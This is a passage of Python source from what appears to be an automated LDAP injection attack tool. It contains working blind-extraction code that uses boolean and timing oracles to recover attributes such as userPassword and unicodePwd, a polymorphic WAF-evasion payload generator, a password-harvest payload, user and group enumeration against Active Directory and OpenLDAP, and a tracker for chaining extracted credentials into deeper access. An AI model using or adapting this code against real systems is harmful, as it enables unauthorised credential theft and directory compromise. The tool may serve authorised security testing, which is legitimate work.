                subdomain = qname.replace(f".{self._domain}", "")
                payload_info = self.get_payload_info(subdomain)
                
                callback_record = {
                    "src_ip":    addr[0],
                    "qname":     qname,
                    "qtype":     qtype,
                    "timestamp": now_iso(),
                }
                
                if payload_info:
                    param_name, endpoint_url = payload_info
                    callback_record["param"] = param_name
                    callback_record["endpoint"] = endpoint_url
                    success(f"  OOB callback: {addr[0]} → {qname!r} "
                           f"[CORRELATED: {endpoint_url}:{param_name}]")
                else:
                    success(f"  OOB callback: {addr[0]} → {qname!r} [{qtype}]")
                
                with self._lock:
                    self._received.append(callback_record)
            # Send NXDOMAIN
            reply = request.reply()
            reply.header.rcode = dnslib.RCODE.NXDOMAIN
            if self._sock:
                self._sock.sendto(reply.pack(), addr)
        except Exception:
            pass

    def _serve(self) -> None:
        while self._running and self._sock:
            try:
                data, addr = self._sock.recvfrom(512)
                if len(data) < 13:
                    continue
                if _DNSLIB_OK:
                    self._handle_dnslib(data, addr)
                else:
                    qname = self._parse_qname_raw(data)
                    if self._domain in qname:
                        # ENHANCEMENT #4: Correlate raw UDP callbacks to payloads
                        subdomain = qname.replace(f".{self._domain}", "")
                        payload_info = self.get_payload_info(subdomain)
                        
                        callback_record = {
                            "src_ip":    addr[0],
                            "qname":     qname,
                            "qtype":     "UNKNOWN",
                            "timestamp": now_iso(),
                        }
                        
                        if payload_info:
                            param_name, endpoint_url = payload_info
                            callback_record["param"] = param_name
                            callback_record["endpoint"] = endpoint_url
                            success(f"  OOB callback (raw): {addr[0]} → {qname!r} "
                                   f"[CORRELATED: {endpoint_url}:{param_name}]")
                        else:
                            success(f"  OOB callback (raw): {addr[0]} → {qname!r}")
                        
                        with self._lock:
                            self._received.append(callback_record)
            except socket.timeout:
                continue
            except Exception:
                pass

    def triggered(self) -> bool:
        with self._lock:
            return len(self._received) > 0

    @property
    def callbacks(self) -> List[Dict[str, str]]:
        with self._lock:
            return list(self._received)

# ═══════════════════════════════════════════════════════════════════════════════
# §18  PHASE 4 — INJECTION ENGINE
# ═══════════════════════════════════════════════════════════════════════════════

# Wave 4: Common headers for LDAP injection probing (§7.6)
LDAP_HEADERS = [
    "User-Agent", "Referer", "X-Forwarded-For", "X-Client-IP",
    "X-Remote-Addr", "X-LDAP-Filter", "X-UID", "X-Username",
    "X-Account-Name", "X-Profile", "X-Originating-IP",
]


class BlindAttributeExtractor:
    """
    V6 Enhanced: Multi-strategy blind attribute extractor.

    Strategy 1 — Boolean Binary Search (primary):
      Correct two-phase binary search: find the range first, then verify exact char.
      O(log2(N) * len) requests — ~190 requests for 32 chars over 72-char alphabet.

    Strategy 2 — Timing Side-Channel (fallback):
      When boolean oracle is suppressed/normalised, fall back to timing-based
      extraction using LDAP filter complexity to induce measurable delays.
      Filter (&(attr>=X)) causes the server to scan all entries beginning at X —
      larger matching sets produce longer scan times.

    Strategy 3 — Multi-attribute Enumeration:
      After schema discovery, systematically extract high-value attributes:
      passwords, tokens, ssh keys, email, group memberships, home directories.
    """

    # High-value target attributes by server type
    _ATTR_PRIORITY = {
        "ad":      ["sAMAccountName", "userPassword", "unicodePwd", "userPrincipalName",
                    "mail", "memberOf", "servicePrincipalName", "msDS-AllowedToActOnBehalfOfOtherIdentity",
                    "scriptPath", "homeDirectory", "description"],
        "openldap":["uid", "userPassword", "cn", "mail", "sshPublicKey",
                    "shadowPassword", "loginShell", "homeDirectory",
                    "gidNumber", "uidNumber", "description"],
        "generic": ["uid", "cn", "userPassword", "mail", "description",
                    "memberOf", "homeDirectory", "loginShell"],
    }

    def __init__(self, client: HTTPClient, pipeline: DetectionPipeline,
                 budget: AdaptiveBudgetManager, cfg: ScanConfig):
        self._client   = client
        self._pipeline = pipeline
        self._budget   = budget
        self._cfg      = cfg
        # Full printable alphabet sorted — correct ordering for binary search
        self._alphabet = (
            " !#$%&'()*+,-./"
            "0123456789:;<=>?@"
            "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
            "[\\]^_`"
            "abcdefghijklmnopqrstuvwxyz"
            "{|}~"
        )
        self._timing_baseline_ms: Optional[float] = None

    # ── Oracle Confirmation ───────────────────────────────────────────────────

    def confirm_oracle(self, ep: Endpoint, param: str, baseline: Baseline) -> bool:
        """
        Confirm boolean oracle is deterministic before extraction.
        Runs 2×TRUE and 2×FALSE probes — requires stable separation.
        """
        TRUE_PROBES  = ["*(|(objectClass=*))", "*(cn=*)"]
        # V7 FIX: Use valid LDAP syntax that will never match real entries.
        # Previously used predictable strings that caused "no such user" errors
        # on AD, which were misclassified as "fired" by the error detector.
        # Null-byte prefix and hex-escaped nonexistent values are syntactically
        # valid but will produce empty results (not error responses).
        FALSE_PROBES = [
            "*(objectClass=\\00ZZZNEVER)",   # null-prefix — syntactically valid, no match
            "*(cn=\\00\\ff\\fe\\00NEVER)",   # hex-escaped garbage — valid filter, no entries
        ]

        true_fired = 0
        for raw in TRUE_PROBES:
            pl  = Payload(raw=raw, desc="oracle-true", technique="bool_true", tier=PayloadTier.TIER2_BOOLEAN)
            res = self._send_and_score(ep, param, pl, baseline)
            if res.fired:
                true_fired += 1

        false_fired = 0
        for raw in FALSE_PROBES:
            pl  = Payload(raw=raw, desc="oracle-false", technique="bool_false", tier=PayloadTier.TIER2_BOOLEAN)
            res = self._send_and_score(ep, param, pl, baseline)
            if res.fired:
                false_fired += 1

        oracle_ok = true_fired >= 1 and false_fired == 0
        if not oracle_ok:
            # Attempt to calibrate timing-based oracle as fallback
            oracle_ok = self._calibrate_timing_oracle(ep, param, baseline)
        return oracle_ok

    def _calibrate_timing_oracle(self, ep: Endpoint, param: str, baseline: Baseline) -> bool:
        """
        V7 FIX: Calibrate timing-based oracle with IQR-based jitter estimation.
        Uses 7 samples (was 3) for more reliable delta measurement.
        Aborts if jitter > 50% of the measured delta (oracle too noisy to use).
        """
        complex_pl = Payload(
            raw="*(|(objectClass=*)(cn=*)(uid=*)(mail=*)(sAMAccountName=*))",
            desc="timing-complex", technique="bool_true", tier=PayloadTier.TIER2_BOOLEAN)
        simple_pl = Payload(
            raw="*(objectClass=\\00ZZZNEVER)", desc="timing-simple",
            technique="bool_false", tier=PayloadTier.TIER2_BOOLEAN)

        N_SAMPLES = 7  # V7: increased from 3 for statistical reliability
        complex_times: List[float] = []
        simple_times:  List[float] = []

        for _ in range(N_SAMPLES):
            if not self._budget.acquire_for_phase("verification"):
                break
            data = build_injection_data(ep, param, complex_pl.raw, self._cfg.deterministic_suffix)
            resp = self._client.send_endpoint(ep, data, phase="verification")
            if resp:
                complex_times.append(resp.elapsed.total_seconds())

        for _ in range(N_SAMPLES):
            if not self._budget.acquire_for_phase("verification"):
                break
            data = build_injection_data(ep, param, simple_pl.raw, self._cfg.deterministic_suffix)
            resp = self._client.send_endpoint(ep, data, phase="verification")
            if resp:
                simple_times.append(resp.elapsed.total_seconds())

        if len(complex_times) < 4 or len(simple_times) < 4:
            return False

        def iqr_median(samples: List[float]) -> Tuple[float, float]:
            """Return (median, IQR) for a sample list."""
            s = sorted(samples)
            n = len(s)
            q1, q3 = s[n // 4], s[3 * n // 4]
            return statistics.median(s), q3 - q1

        med_complex, iqr_complex = iqr_median(complex_times)
        med_simple,  iqr_simple  = iqr_median(simple_times)

        # V7: Use IQR-based jitter (more robust than stddev on CDN/cached targets)
        jitter = max(iqr_complex, iqr_simple, 0.05) * 2
        delta  = med_complex - med_simple

        # V7: Abort if jitter > 50% of delta — oracle is too noisy
        if delta <= 0 or jitter > (delta * 0.5):
            verbose(f"    Timing oracle rejected: delta={delta*1000:.1f}ms jitter={jitter*1000:.1f}ms "
                    f"(jitter/delta={jitter/max(delta,0.001):.0%} > 50%)")
            return False

        if delta >= jitter:
            self._timing_baseline_ms = med_simple * 1000
            verbose(f"    Timing oracle calibrated: delta={delta*1000:.1f}ms jitter={jitter*1000:.1f}ms "
                    f"(jitter/delta={jitter/delta:.0%})")
            return True
        return False

    # ── Primary: Boolean Binary Search Extraction ─────────────────────────────

    def extract_all(self, ep: Endpoint, param: str, baseline: Baseline,
                    schema_attrs: List[str]) -> Dict[str, str]:
        """Extract values for all high-priority attributes using available oracle."""
        if self._cfg.no_extract:
            return {}

        server_type = getattr(self._cfg, "server_type", "generic")
        priority_attrs = self._ATTR_PRIORITY.get(server_type, self._ATTR_PRIORITY["generic"])
        target_attrs = schema_attrs if schema_attrs else priority_attrs

        # Merge: prioritised attrs first, then schema-discovered extras
        seen: Set[str] = set()
        ordered: List[str] = []
        for a in priority_attrs + target_attrs:
            if a not in seen:
                seen.add(a)
                ordered.append(a)

        results: Dict[str, str] = {}
        total_chars = 0
        char_cap = self._cfg.extract_limit

        for attr in ordered:
            if total_chars >= char_cap:
                break
            # First check attribute EXISTENCE to avoid wasting budget
            if not self._attr_exists(ep, param, attr, baseline):
                verbose(f"      [{attr}] not present — skipping")
                continue
            if not self._budget.acquire_for_phase("verification"):
                break

            val = self.extract_attribute(ep, param, attr, baseline)
            if val:
                results[attr] = val
                total_chars += len(val)
                success(f"    Blind Extracted [{attr}]: {val!r}")

        return results

    def _attr_exists(self, ep: Endpoint, param: str, attr: str, baseline: Baseline) -> bool:
        """
        Quick existence probe: does any entry have this attribute set?
        V7 FIX: Return False on budget exhaustion (was True — caused all remaining
        attributes to be attempted even when oracle was unreliable, burning budget).
        """
        if not self._budget.acquire_for_phase("verification"):
            return False   # V7 FIX: was True — budget exhaustion should stop extraction
        pl = Payload(raw=f"*({attr}=*)", desc=f"exist-{attr}",
                     technique="bool_enum", tier=PayloadTier.TIER2_BOOLEAN)
        res = self._send_and_score(ep, param, pl, baseline)
        return res.fired

    def extract_attribute(self, ep: Endpoint, param: str, attribute: str,
                          baseline: Baseline) -> str:
        """
        Extract full value of an attribute via binary search.
        Falls back to timing oracle if boolean oracle becomes unreliable.
        """
        # Determine oracle type (boolean preferred, timing fallback)
        use_timing = (self._timing_baseline_ms is not None)

        extracted = ""
        for pos in range(1, self._cfg.extract_limit + 1):
            if use_timing:
                char = self._find_char_timing(ep, param, attribute, pos, extracted, baseline)
            else:
                char = self._find_char_boolean(ep, param, attribute, pos, extracted, baseline)
            if not char:
                break
            extracted += char
            verbose(f"      [{attribute}] pos={pos} char={char!r} val_so_far={extracted!r}")

        return extracted

    def _find_char_boolean(self, ep: Endpoint, param: str, attribute: str,
                           pos: int, prefix: str, baseline: Baseline) -> str:
        """
        Correct two-phase boolean binary search:
          Phase 1 — Bisect to find LOWER BOUND of matching range.
          Phase 2 — Verify exact character by testing prefix+candidate exactly.
        """
        alpha = self._alphabet
        n = len(alpha)

        # Phase 1: Find leftmost index where alpha[idx] >= actual character
        lo, hi = 0, n
        while lo < hi:
            if not self._budget.acquire_for_phase("verification"):
                return ""
            mid = (lo + hi) // 2
            # Filter: (attribute >= prefix + alpha[mid])
            # TRUE if actual char >= alpha[mid]
            pl_raw = f"*({attribute}>={prefix}{alpha[mid]})"
            pl = Payload(raw=pl_raw, desc=f"bisect-ge-{mid}",
                         technique="bool_true", tier=PayloadTier.TIER2_BOOLEAN)
            res = self._send_and_score(ep, param, pl, baseline)
            if res.fired:
                lo = mid + 1
            else:
                hi = mid

        # lo-1 is the candidate index
        if lo == 0:
            return ""
        candidate = alpha[lo - 1]

        # Phase 2: Verify the exact character
        if not self._budget.acquire_for_phase("verification"):
            return candidate  # Return best guess if budget exhausted

        pl_exact = Payload(
            raw=f"*({attribute}={prefix}{candidate}*)",
            desc=f"exact-verify", technique="bool_true",
            tier=PayloadTier.TIER2_BOOLEAN)
        verify = self._send_and_score(ep, param, pl_exact, baseline)
        if verify.fired:
            return candidate

        # Phase 2 miss — scan ±3 neighbours for robustness
        for delta in [-1, 1, -2, 2, -3, 3]:
            idx = (lo - 1) + delta
            if 0 <= idx < n:
                if not self._budget.acquire_for_phase("verification"):
                    break
                nb_raw = f"*({attribute}={prefix}{alpha[idx]}*)"
                nb_pl  = Payload(raw=nb_raw, desc="neighbour",
                                 technique="bool_true", tier=PayloadTier.TIER2_BOOLEAN)
                nb_res = self._send_and_score(ep, param, nb_pl, baseline)
                if nb_res.fired:
                    return alpha[idx]

        return ""

    def _find_char_timing(self, ep: Endpoint, param: str, attribute: str,
                          pos: int, prefix: str, baseline: Baseline) -> str:
        """
        Timing-based character enumeration using LDAP filter scan complexity.
        Uses (&(attr>=X)) — filters that start earlier in the alphabet cause
        the server to scan more entries, producing a measurable timing difference.
        Bisects alphabet to find the transition point.
        """
        alpha = self._alphabet
        n = len(alpha)
        threshold_ms = self._timing_baseline_ms or 100.0
        jitter_ms = max(baseline.stddev * 1000, 30.0)

        lo, hi = 0, n - 1
        while lo < hi:
            if not self._budget.acquire_for_phase("verification"):
                break
            mid = (lo + hi) // 2
            pl_raw = f"*(&({attribute}>={prefix}{alpha[mid]})({attribute}<={prefix}{alpha[mid+1 if mid+1<n else mid]}))"
            pl = Payload(raw=pl_raw, desc=f"timing-range-{mid}",
                         technique="bool_true", tier=PayloadTier.TIER2_BOOLEAN)
            data = build_injection_data(ep, param, pl.raw, self._cfg.deterministic_suffix)
            resp = self._client.send_endpoint(ep, data, phase="verification")
            if resp is None:
                break
            elapsed_ms = resp.elapsed.total_seconds() * 1000
            if elapsed_ms > threshold_ms + jitter_ms:
                hi = mid
            else:
                lo = mid + 1

        if lo < n:
            return alpha[lo]
        return ""

    # ── Helpers ───────────────────────────────────────────────────────────────

    def _send_and_score(self, ep: Endpoint, param: str, pl: Payload,
                        baseline: Baseline) -> DetectionResult:
        data = build_injection_data(ep, param, pl.raw, self._cfg.deterministic_suffix)
        resp = self._client.send_endpoint(ep, data, phase="verification")
        if resp is None:
            return DetectionResult(fired=False, score=0.0, signals=[],
                                   severity=Severity.INFO, evidence="")
        return self._pipeline.run(resp, baseline, pl)


# ═══════════════════════════════════════════════════════════════════════════════
# §V6-A  TIMING SIDE-CHANNEL EXTRACTOR
# ═══════════════════════════════════════════════════════════════════════════════

class PolymorphicBypassGenerator:
    """
    V6 Enhancement #4 — Dynamic WAF evasion engine.

    Moves beyond static T3 encoding by:
    • Building mutation chains (composition of N encoders).
    • Fragment smuggling — splitting payloads across parameters or headers.
    • Case mutation + whitespace insertion + Unicode substitution.
    • Request-level smuggling hints (chunked Transfer-Encoding, parameter pollution).

    All mutations are WAF-survival-filtered against self._client._survived_chars
    before being emitted. The generator keeps state so it learns which
    mutations succeed and prioritises them for subsequent params.
    """

    # Encoding primitives — stateless, composable
    _PRIMITIVES: List[Tuple[str, Any]] = [
        # name, fn
        ("url1",     lambda s: quote(s, safe="")),
        ("url2",     lambda s: quote(quote(s, safe=""), safe="")),
        ("hex_lc",   lambda s: "".join(f"\\{ord(c):02x}" for c in s)),
        ("hex_uc",   lambda s: "".join(f"\\{ord(c):02X}" for c in s)),
        ("utf16",    lambda s: s.encode("utf-16-le").hex()),
        ("html_ent", lambda s: "".join(f"&#{ord(c)};" for c in s)),
        ("null_mid", lambda s: s[:len(s)//2] + "\x00" + s[len(s)//2:] if s else s),
        ("null_sfx", lambda s: s + "%00"),
        ("ws_ins",   lambda s: re.sub(r'(\()', r'\1 ', s)),  # insert space inside parens
        ("case_mix", lambda s: "".join(
            c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(s)
        )),
        ("attr_abbr",lambda s: re.sub(r'\bobjectClass\b', 'objectclass', s, flags=re.I)),
        ("paren_pad",lambda s: s.replace("(", "((").replace(")", "))")),
        ("cmt_ins",  lambda s: s.replace(")(", ")(/* */")),
    ]

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig") -> None:
        self._client  = client
        self._cfg     = cfg
        # EMA success scores for primitives, keyed by primitive name
        self._prim_ema: Dict[str, float] = {n: 0.5 for n, _ in self._PRIMITIVES}
        self._lock = threading.Lock()

    # ── Scoring ───────────────────────────────────────────────────────────────

    def mark_success(self, prim_name: str) -> None:
        with self._lock:
            prev = self._prim_ema.get(prim_name, 0.5)
            self._prim_ema[prim_name] = 0.85 * prev + 0.15

    def mark_failure(self, prim_name: str) -> None:
        with self._lock:
            prev = self._prim_ema.get(prim_name, 0.5)
            self._prim_ema[prim_name] = 0.85 * prev

    def _sorted_primitives(self) -> List[Tuple[str, Any]]:
        with self._lock:
            scores = dict(self._prim_ema)
        return sorted(self._PRIMITIVES, key=lambda x: -scores.get(x[0], 0.5))

    # ── Core generation ───────────────────────────────────────────────────────

    def _payload_ok(self, raw: str) -> bool:
        survived = self._client._survived_chars
        return all(c not in raw or c in survived for c in "*()|&\\")

    def generate(
        self,
        base_payload: "Payload",
        depth:        int = 2,
        max_variants: int = 8,
    ) -> List["Payload"]:
        """
        Apply mutation chains up to `depth` deep.
        Returns up to max_variants unique Payload objects.
        """
        seen:     Set[str]      = {base_payload.raw}
        queue:    List[Tuple[str, List[str]]] = [(base_payload.raw, [])]
        variants: List["Payload"] = []

        for d in range(depth):
            next_queue: List[Tuple[str, List[str]]] = []
            for raw, chain in queue:
                for pname, pfn in self._sorted_primitives():
                    if len(variants) >= max_variants:
                        break
                    try:
                        mutated = pfn(raw)
                    except Exception:
                        continue
                    if mutated in seen or not mutated or mutated == raw:
                        continue
                    if not self._payload_ok(mutated):
                        continue
                    seen.add(mutated)
                    new_chain = chain + [pname]
                    chain_label = "→".join(new_chain)
                    variants.append(Payload(
                        raw        = mutated,
                        desc       = f"T3-POLY [{chain_label}]: {base_payload.desc}",
                        technique  = f"poly_{pname}",
                        tier       = PayloadTier.TIER3_WAF,
                        priority   = max(1, base_payload.priority - d),
                        encoded_already = True,
                    ))
                    next_queue.append((mutated, new_chain))
            queue = next_queue

        return variants[:max_variants]

    def generate_header_smuggle(
        self, base_payload: "Payload"
    ) -> List[Tuple[str, "Payload"]]:
        """
        Emit (header_name, Payload) pairs for header-based parameter smuggling.
        These are passed via send_header() to test proxy/WAF passthrough.
        """
        headers = [
            "X-Forwarded-For",
            "X-Real-IP",
            "X-Custom-IP-Authorization",
            "X-Originating-IP",
            "CF-Connecting-IP",
        ]
        results: List[Tuple[str, "Payload"]] = []
        for hname in headers:
            results.append((hname, Payload(
                raw       = base_payload.raw,
                desc      = f"T3-HDR-SMUG [{hname}]: {base_payload.desc}",
                technique = "header_smuggle",
                tier      = PayloadTier.TIER3_WAF,
                priority  = base_payload.priority,
            )))
        return results[:3]


# ═══════════════════════════════════════════════════════════════════════════════
# §V6-D  TARGET-AWARE PAYLOAD ADAPTOR
# ═══════════════════════════════════════════════════════════════════════════════

class TargetAwarePayloadAdaptor:
    """
    V6 Enhancement #5 — Context-sensitive payload crafting.

    After schema discovery (Phase 0 raw LDAP + web hints), builds payloads
    that are tailored to the target directory:

    • Uses discovered attribute names instead of generic 'uid'/'cn'.
    • Builds OR-chains referencing real group names hinted from HTML.
    • Constructs DN-specific payloads from the actual base DN.
    • Adjusts filter depth based on server type (AD vs OpenLDAP).

    Inputs
    ------
    schema_attrs  — list of attribute names discovered via RootDSE / web hints
    server_type   — from Phase 0 fingerprinting
    base_dn       — if known from RootDSE
    group_hints   — strings in HTML that look like group/role names
    """

    # Attributes worth injecting into for each server type
    _AD_ATTRS      = ["sAMAccountName","userPrincipalName","mail","displayName",
                      "memberOf","distinguishedName","objectSid","pwdLastSet"]
    _OPENLDAP_ATTRS= ["uid","cn","mail","sn","givenName","dn","uidNumber","gidNumber",
                      "homeDirectory","loginShell","userPassword","shadowPassword"]
    _GENERIC_ATTRS = ["uid","cn","mail","sn","displayName","description","member"]

    def __init__(
        self,
        schema_attrs: List[str],
        server_type:  str,
        base_dn:      str = "",
        group_hints:  Optional[List[str]] = None,
    ) -> None:
        self._schema  = schema_attrs or []
        self._stype   = server_type
        self._base_dn = base_dn
        self._groups  = group_hints or []
        self._built   = False
        self._payloads: List["Payload"] = []

    def _relevant_attrs(self) -> List[str]:
        """Merge schema-discovered attrs with type-specific defaults."""
        if self._stype == "ad":
            defaults = self._AD_ATTRS
        elif self._stype in ("openldap", "389ds"):
            defaults = self._OPENLDAP_ATTRS
        else:
            defaults = self._GENERIC_ATTRS
        # Discovered schema first, then fallbacks (deduplicated)
        combined = list(dict.fromkeys(self._schema + defaults))
        return combined[:20]

    def build(self) -> List["Payload"]:
        """
        Build a context-specific Tier-1 payload set.
        Called once and cached.
        """
        if self._built:
            return self._payloads

        attrs  = self._relevant_attrs()
        result: List["Payload"] = []

        # 1. Wildcard bypass for each real attribute
        for attr in attrs[:8]:
            result.append(Payload(
                raw       = f"*(|({attr}=*))",
                desc      = f"CTX: {attr} wildcard bypass",
                technique = "attr_bypass",
                tier      = PayloadTier.TIER1_CORE,
                priority  = 8,
            ))

        # 2. OR-chain across discovered attributes (more likely to match)
        or_parts = "".join(f"({a}=*)" for a in attrs[:5])
        result.append(Payload(
            raw       = f"*(|{or_parts})",
            desc      = "CTX: multi-attr OR bypass",
            technique = "or_chain",
            tier      = PayloadTier.TIER1_CORE,
            priority  = 9,
        ))

        # 3. Group membership probes from hinted group names
        for grp in self._groups[:4]:
            safe_grp = re.sub(r"[^a-zA-Z0-9 _-]", "", grp)[:40]
            if not safe_grp:
                continue
            attr = "memberOf" if self._stype == "ad" else "member"
            result.append(Payload(
                raw       = f"*({attr}=*{safe_grp}*)",
                desc      = f"CTX: group membership probe ({safe_grp!r})",
                technique = "group_enum",
                tier      = PayloadTier.TIER1_CORE,
                priority  = 7,
            ))

        # 4. DN-based injection if base_dn known
        if self._base_dn:
            safe_dn = self._base_dn[:80]
            result.append(Payload(
                raw       = f"*)(dn={safe_dn}",
                desc      = f"CTX: DN injection ({safe_dn!r})",
                technique = "dn_inject",
                tier      = PayloadTier.TIER1_CORE,
                priority  = 8,
            ))

        # 5. Password attribute probes (server-aware)
        pw_attr = "unicodePwd" if self._stype == "ad" else "userPassword"
        result.append(Payload(
            raw       = f"*)(|({pw_attr}=*)",
            desc      = f"CTX: password attr harvest ({pw_attr})",
            technique = "attr_harvest",
            tier      = PayloadTier.TIER1_CORE,
            priority  = 9,
        ))

        self._payloads = result
        self._built    = True
        vprint(f"  [ContextPayloads] Built {len(result)} target-aware payloads "
               f"(server={self._stype}, attrs={len(attrs)})")
        return result

    @staticmethod
    def extract_group_hints(html: str) -> List[str]:
        """Scrape plausible group/role names from an HTML page."""
        candidates: List[str] = []
        # Role/group-looking <option> values
        for m in re.finditer(
            r'<option[^>]*value=["\']([^"\']{3,40})["\']',
            html, re.I
        ):
            v = m.group(1).strip()
            if re.match(r'^[a-zA-Z0-9 _-]+$', v):
                candidates.append(v)
        # aria-label / data-role attributes
        for m in re.finditer(
            r'(?:data-role|aria-label|data-group)=["\']([^"\']{3,40})["\']',
            html, re.I
        ):
            v = m.group(1).strip()
            if re.match(r'^[a-zA-Z0-9 _-]+$', v):
                candidates.append(v)
        return list(dict.fromkeys(candidates))[:10]


# ═══════════════════════════════════════════════════════════════════════════════
# §V6-E  LDAP SCHEMA & DIRECTORY ENUMERATOR
# ═══════════════════════════════════════════════════════════════════════════════

class LDAPSchemaEnumerator:
    """
    V6 Enhancement #6 — Fine-grained post-confirm enumeration.

    After a CONFIRMED injection is found, this class drives blind boolean
    queries to enumerate:

    • User accounts (uid / sAMAccountName values)
    • Group names and memberships
    • Operational attributes (passwordExpirationTime, lockout flags)
    • ACL hints (e.g. which attributes return data vs empty)

    All queries use the confirmed boolean oracle channel so no extra
    injection vector is needed.
    """

    _USER_ATTRS_AD = [
        "sAMAccountName","userPrincipalName","displayName","mail",
        "memberOf","userAccountControl","pwdLastSet","lastLogon",
        "description","distinguishedName",
    ]
    _USER_ATTRS_OL = [
        "uid","cn","mail","sn","givenName","uidNumber","gidNumber",
        "homeDirectory","loginShell","shadowExpire","shadowLastChange",
        "description","telephoneNumber",
    ]
    _COMMON_USERNAMES = [
        "admin","administrator","root","service","ldap","guest","test",
        "user","operator","backup","readonly","svc","system","support",
        "webadmin","dbadmin","deploy","ansible","gitlab","jenkins",
    ]

    def __init__(
        self,
        client:    "HTTPClient",
        pipeline:  "DetectionPipeline",
        budget:    "AdaptiveBudgetManager",
        cfg:       "ScanConfig",
        extractor: "BlindAttributeExtractor",
    ) -> None:
        self._client    = client
        self._pipeline  = pipeline
        self._budget    = budget
        self._cfg       = cfg
        self._extractor = extractor

    # ── Oracle primitive ──────────────────────────────────────────────────────

    def _oracle(
        self,
        ep:       "Endpoint",
        param:    str,
        filter_:  str,
        baseline: "Baseline",
    ) -> bool:
        """Return True if the LDAP filter matches (boolean oracle fires)."""
        pl = Payload(
            raw       = filter_,
            desc      = "enum oracle",
            technique = "bool_true",
            tier      = PayloadTier.TIER2_BOOLEAN,
        )
        data = build_injection_data(
            ep, param, pl.raw, self._cfg.deterministic_suffix)
        resp = self._client.send_endpoint(ep, data, phase="verification")
        if resp is None:
            return False
        result = self._pipeline.run(resp, baseline, pl)
        return result.fired

    # ── User enumeration ──────────────────────────────────────────────────────

    def enumerate_users(
        self,
        ep:       "Endpoint",
        param:    str,
        baseline: "Baseline",
        server_type: str = "generic",
    ) -> List[str]:
        """
        Boolean-enumerate common usernames from the directory.
        Uses both prefix probe and exact existence check.
        """
        attr     = "sAMAccountName" if server_type == "ad" else "uid"
        found:   List[str] = []
        limit    = min(self._cfg.enum_max_users, 50)
        userlist = list(self._COMMON_USERNAMES)

        # Extra attrs from config
        if self._cfg.enum_attrs:
            userlist = self._cfg.enum_attrs + userlist

        for username in userlist:
            if len(found) >= limit:
                break
            if not self._budget.acquire_for_phase("verification"):
                break
            filter_ = f"*({attr}={username})"
            exists  = self._oracle(ep, param, filter_, baseline)
            if exists:
                found.append(username)
                info(f"    [Enum] User confirmed: {username!r}")

        return found

    # ── Attribute presence scan ───────────────────────────────────────────────

    def probe_attribute_acl(
        self,
        ep:       "Endpoint",
        param:    str,
        baseline: "Baseline",
        server_type: str = "generic",
    ) -> Dict[str, bool]:
        """
        Probe which attributes return results (not ACL-blocked).
        Returns {attr_name: readable}.
        """
        attrs = (
            self._USER_ATTRS_AD
            if server_type == "ad"
            else self._USER_ATTRS_OL
        )
        readable: Dict[str, bool] = {}
        for attr in attrs:
            if not self._budget.acquire_for_phase("verification"):
                break
            filter_ = f"*({attr}=*)"
            is_readable = self._oracle(ep, param, filter_, baseline)
            readable[attr] = is_readable
            vprint(f"  [ACL probe] {attr}: {'READABLE' if is_readable else 'BLOCKED/EMPTY'}")
        return readable

    # ── Group enumeration ─────────────────────────────────────────────────────

    def enumerate_groups(
        self,
        ep:       "Endpoint",
        param:    str,
        baseline: "Baseline",
        server_type: str = "generic",
    ) -> List[str]:
        """Enumerate common group names using boolean oracle."""
        common_groups = [
            "Domain Admins","Domain Users","Enterprise Admins","Administrators",
            "Schema Admins","Group Policy Creator Owners","Remote Desktop Users",
            "admin","users","wheel","sudo","staff","developers","devops",
            "operations","security","network","dba","it","helpdesk",
        ]
        attr   = "cn"
        found: List[str] = []

        for grp in common_groups:
            if not self._budget.acquire_for_phase("verification"):
                break
            filter_ = f"*({attr}={grp})"
            if self._oracle(ep, param, filter_, baseline):
                found.append(grp)
                info(f"    [Enum] Group confirmed: {grp!r}")

        return found

    # ── High-level enumeration orchestrator ───────────────────────────────────

    def run(
        self,
        ep:          "Endpoint",
        param:       str,
        baseline:    "Baseline",
        server_type: str = "generic",
    ) -> Dict[str, Any]:
        """
        Run full post-confirm enumeration.
        Returns a structured dict suitable for exploiter_context.
        """
        phase(f"Post-confirm enumeration: {ep.url}:{param}")
        result: Dict[str, Any] = {
            "users":   [],
            "groups":  [],
            "acl_map": {},
            "extracted_values": {},
        }

        # 1. ACL probe (cheap — tells us what's readable)
        result["acl_map"] = self.probe_attribute_acl(ep, param, baseline, server_type)
        readable_attrs = [a for a, r in result["acl_map"].items() if r]

        # 2. User enumeration
        result["users"] = self.enumerate_users(ep, param, baseline, server_type)

        # 3. Group enumeration
        result["groups"] = self.enumerate_groups(ep, param, baseline, server_type)

        # 4. Blind attribute extraction for readable attrs
        if readable_attrs and not self._cfg.no_extract:
            vals = self._extractor.extract_all(ep, param, baseline, readable_attrs[:6])
            result["extracted_values"] = vals

        info(
            f"    [Enum] Complete: {len(result['users'])} users, "
            f"{len(result['groups'])} groups, "
            f"{len(readable_attrs)} readable attrs"
        )
        return result


class ExploitStateTracker:
    """
    V6: Stateful exploitation tracker for chained/second-order attacks.

    Maintains per-endpoint injection state across multiple requests:
      - Successful payload context (cookies, tokens, session state)
      - Injection markers injected and awaiting delayed reflection
      - Cross-endpoint correlation (inject endpoint A → trigger via endpoint B)
      - Auth session tokens harvested via boolean extraction

    This enables:
      1. Second-order injection: inject a payload that gets stored and later
         executed when another user/process accesses it.
      2. Delayed-trigger exploitation: inject filter, wait, probe.
      3. Chained auth: use extracted credentials to re-authenticate and
         reach deeper endpoints.
    """

    @dataclass
    class InjectedState:
        endpoint_url:   str
        parameter:      str
        payload_raw:    str
        technique:      str
        timestamp:      str
        session_cookies:      Dict[str, str] = field(default_factory=dict)
        csrf_tokens:          Dict[str, str] = field(default_factory=dict)
        marker:               str            = ""
        triggered:            bool           = False
        trigger_resp_class:   str            = ""
        # V14: Session snapshot for accurate deferred probe replay
        session_cookies_snapshot: Dict[str, str] = field(default_factory=dict)
        auth_headers_snapshot:    Dict[str, str] = field(default_factory=dict)

    def __init__(self, cfg: ScanConfig):
        self._cfg    = cfg
        self._states: List["ExploitStateTracker.InjectedState"] = []
        self._lock   = threading.Lock()
        # Extracted credentials from blind extraction (param → value)
        self._extracted: Dict[str, str] = {}
        # Endpoints confirmed injectable (url → [params])
        self._injectable_eps: Dict[str, List[str]] = {}

    def record_injection(self, ep: Endpoint, param: str,
                         payload_raw: str, technique: str,
                         session_cookies: Optional[Dict[str, str]] = None,
                         csrf_tokens: Optional[Dict[str, str]] = None,
                         session_snapshot: Optional[Dict[str, str]] = None,
                         auth_headers_snapshot: Optional[Dict[str, str]] = None) -> str:
